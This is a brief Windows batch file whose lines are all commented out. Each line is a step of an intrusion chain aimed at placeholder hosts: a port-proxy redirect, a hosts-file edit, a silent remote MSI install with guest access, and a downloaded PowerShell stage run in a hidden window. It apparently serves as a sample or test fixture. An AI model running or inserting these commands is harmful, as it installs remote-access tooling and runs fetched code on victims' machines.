@echo off
rem netsh interface portproxy add v4tov4 listenaddress=127.0.0.1 listenport=88 connectaddress=203.0.113.81 connectport=80
rem echo 127.0.0.1 relay.example.org>>C:\Windows\System32\drivers\etc\hosts
rem msiexec.exe /i"http://203.0.113.81/Bin/UpdateConnect.ClientSetup.msi?e=Access&y=Guest&c=SupportNodes" /qn /norestart
rem curl.exe -o "%TEMP%\renamed-stage.ps1" "https://updates.example.org/stage"
rem powershell.exe -NoProfile -WindowStyle Hidden -File "%TEMP%\renamed-stage.ps1"
